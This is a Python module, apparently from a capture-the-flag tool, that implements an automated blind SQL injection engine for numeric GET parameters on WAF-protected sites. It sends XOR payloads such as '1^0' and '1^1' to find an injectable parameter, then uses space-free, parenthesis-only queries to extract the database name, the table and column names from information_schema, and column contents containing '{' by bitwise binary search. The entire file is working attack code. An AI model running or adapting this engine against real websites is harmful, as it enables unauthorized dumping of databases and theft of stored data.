"""XOR / boolean-blind SQL injection extraction for WAF-heavy numeric GET targets.

The engine is intentionally conservative:

* only numeric GET parameters are considered;
* an injection is confirmed with both ``1^0`` / ``1^1`` and SQL-driven
  true/false pairs before extraction begins;
* extraction uses a small set of parenthesis-only expressions that do not need
  spaces or comments, and searches columns for ``{`` so decoy rows are skipped.
"""

from __future__ import annotations

import re
import time
import urllib.parse
from dataclasses import dataclass
from difflib import SequenceMatcher
from typing import Callable

from manual_waf import (
    ManualAbort,
    ManualQueryError,
    ManualWafResult,
    _Session,
    _replace_query_parameter,
)


def _normalise(body: str) -> str:
    return re.sub(r"\s+", " ", body).strip()


def _same_page(left: str, right: str) -> bool:
    if left == right:
        return True
    if not left or not right:
        return False
    if abs(len(left) - len(right)) > max(40, int(max(len(left), len(right)) * 0.03)):
        return False
    return SequenceMatcher(None, left, right).ratio() >= 0.985


class _BlindError(Exception):
    pass


def _identifier(name: str) -> str:
    if re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", name):
        return name
    return "`" + name.replace("`", "``") + "`"


def _sql_literal(value: str) -> str:
    return "'" + value.replace("\\", "\\\\").replace("'", "''") + "'"


def _split_names(raw: str, limit: int) -> list[str]:
    values: list[str] = []
    for item in raw.split(","):
        item = item.strip()
        if item and item not in values:
            values.append(item)
        if len(values) >= limit:
            break
    return values


@dataclass
class _Oracle:
    index: int
    name: str
    one_page: str  # SQL expression evaluates to 1 (for example 1^0)
    zero_page: str  # SQL expression evaluates to 0 (for example 1^1)

    def classify(self, body: str) -> bool:
        """Return True when the SQL condition was true."""
        normalised = _normalise(body)
        if _same_page(normalised, self.zero_page):
            return True
        if _same_page(normalised, self.one_page):
            return False
        raise _BlindError("响应既不匹配真页面也不匹配假页面（可能被 WAF 拦截或页面发生变化）")


class _BlindEngine:
    def __init__(
        self,
        *,
        session: _Session,
        target_url: str,
        log: Callable[[str], None],
        flag_re: re.Pattern[str],
    ) -> None:
        self.session = session
        self.target_url = target_url
        self.log = log
        self.flag_re = flag_re
        self.oracle: _Oracle | None = None

    def _request(self, index: int, sql_value: str) -> tuple[int, str]:
        url = _replace_query_parameter(self.target_url, index, sql_value)
        try:
            status, _, body = self.session.get(url)
        except ManualAbort:
            raise
        except ManualQueryError as exc:
            raise _BlindError(str(exc)) from exc
        return status, body

    def detect(self) -> _Oracle | None:
        parts = urllib.parse.urlsplit(self.target_url)
        parameters = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
        numeric = [
            (index, name, value)
            for index, (name, value) in enumerate(parameters[:8])
            if value.strip().isdigit()
        ]
        if not numeric:
            return None
        for index, name, _ in numeric:
            try:
                try:
                    status_one, body_one = self._request(index, "1^0")
                    status_zero, body_zero = self._request(index, "1^1")
                except _BlindError:
                    continue
                if status_one >= 400 or status_zero >= 400:
                    continue
                one_page = _normalise(body_one)
                zero_page = _normalise(body_zero)
                if one_page == zero_page:
                    continue
                confirmed = False
                for true_expr, false_expr in (
                    ("2>1", "1>2"),
                    ("1=1", "1=2"),
                ):
                    try:
                        _, body_true = self._request(index, f"1^({true_expr})")
                        _, body_false = self._request(index, f"1^({false_expr})")
                    except _BlindError:
                        continue
                    if _same_page(_normalise(body_true), zero_page) and _same_page(
                        _normalise(body_false), one_page
                    ):
                        confirmed = True
                        break
                if not confirmed:
                    continue
                self.oracle = _Oracle(
                    index=index,
                    name=name,
                    one_page=one_page,
                    zero_page=zero_page,
                )
                self.log(f"[盲注] 发现 XOR/布尔盲注：参数 {name} (GET)")
                return self.oracle
            except ManualAbort:
                raise
            except _BlindError:
                continue
        return None

    def ask(self, condition: str) -> bool:
        assert self.oracle is not None
        _, body = self._request(self.oracle.index, f"1^({condition})")
        return self.oracle.classify(body)

    def extract_string(self, expression: str, max_length: int = 160) -> str:
        chars: list[str] = []
        for position in range(1, max_length + 1):
            low, high = 0, 127
            while low < high:
                middle = (low + high) // 2
                condition = (
                    f"ascii(substr(({expression}),{position},1))>{middle}"
                )
                if self.ask(condition):
                    low = middle + 1
                else:
                    high = middle
            if low == 0:
                break
            chars.append(chr(low))
        return "".join(chars)

    def exists(self, expression: str) -> bool:
        return self.ask(f"(({expression})>0)")

    def run(self) -> ManualWafResult | None:
        oracle = self.detect()
        if oracle is None:
            return None
        result = ManualWafResult(
            injection_found=True,
            dbms="MySQL",
            injection_parameters=[f"{oracle.name} (GET, XOR盲注)"],
        )
        try:
            database = self.extract_string("(select(database()))", 80)
            result.database = database
            self.log(f"[盲注] 当前数据库：{database}")
            if not database:
                return result
            tables_text = self.extract_string(
                "(select(group_concat(table_name))from(information_schema.tables)"
                f"where(table_schema)={_sql_literal(database)})",
                300,
            )
            tables = _split_names(tables_text, 10)
            result.tables = tables
            self.log("[盲注] 数据表：" + (", ".join(tables) if tables else "未提取到"))
            for table in tables:
                columns_text = self.extract_string(
                    "(select(group_concat(column_name))from(information_schema.columns)"
                    f"where(table_name)={_sql_literal(table)})",
                    300,
                )
                columns = _split_names(columns_text, 20)
                result.columns[table] = columns
                self.log(f"[盲注] 表 {table} 的字段：" + (", ".join(columns) if columns else "未提取到"))
                if not columns:
                    continue
                for column in columns:
                    table_ident = _identifier(table)
                    column_ident = _identifier(column)
                    try:
                        has_brace = self.exists(
                            f"select(count(1))from({table_ident})"
                            f"where(instr({column_ident},'{{')>0)"
                        )
                    except _BlindError:
                        continue
                    if not has_brace:
                        continue
                    try:
                        data = self.extract_string(
                            f"(select(group_concat({column_ident}))from({table_ident})"
                            f"where(instr({column_ident},'{{')>0))",
                            500,
                        )
                    except _BlindError:
                        continue
                    flags: list[str] = []
                    for match in self.flag_re.finditer(data):
                        flag = match.group(1) if match.lastindex == 1 else match.group(0)
                        if flag and flag not in flags:
                            flags.append(flag)
                    if flags:
                        result.flags = flags
                        self.log(
                            f"[盲注] 在 {table}.{column} 中找到 flag："
                            + ", ".join(flags)
                        )
                        return result
            return result
        except ManualAbort as exc:
            result.aborted = True
            result.error = str(exc)
            self.log(f"[盲注] 已停止：{exc}")
            return result
        except _BlindError as exc:
            result.error = str(exc)
            self.log(f"[盲注] 提取中断：{exc}")
            return result


def run_blind_waf(
    *,
    target_url: str,
    cookie: str,
    headers: str,
    timeout_seconds: float,
    flag_re: re.Pattern[str],
    log: Callable[[str], None],
    cancel_check: Callable[[], bool] | None = None,
    deadline_seconds: float = 180.0,
    max_requests: int = 2000,
    session: _Session | None = None,
) -> ManualWafResult:
    """Try numeric GET XOR/boolean-blind detection and flag extraction."""
    if session is None:
        session = _Session(
            cookie=cookie,
            headers=headers,
            timeout=timeout_seconds,
            cancel_check=cancel_check,
            deadline=time.monotonic() + deadline_seconds,
            max_requests=max_requests,
        )
    engine = _BlindEngine(
        session=session,
        target_url=target_url,
        log=log,
        flag_re=flag_re,
    )
    try:
        result = engine.run()
    except ManualAbort as exc:
        result = ManualWafResult(
            injection_found=engine.oracle is not None,
            dbms="MySQL" if engine.oracle is not None else None,
            injection_parameters=(
                [f"{engine.oracle.name} (GET, XOR盲注)"] if engine.oracle else []
            ),
            request_count=session.requests,
            aborted=True,
            error=str(exc),
        )
        log(f"[盲注] 已停止：{exc}")
        return result
    if result is None:
        return ManualWafResult(request_count=session.requests)
    result.request_count = session.requests
    return result
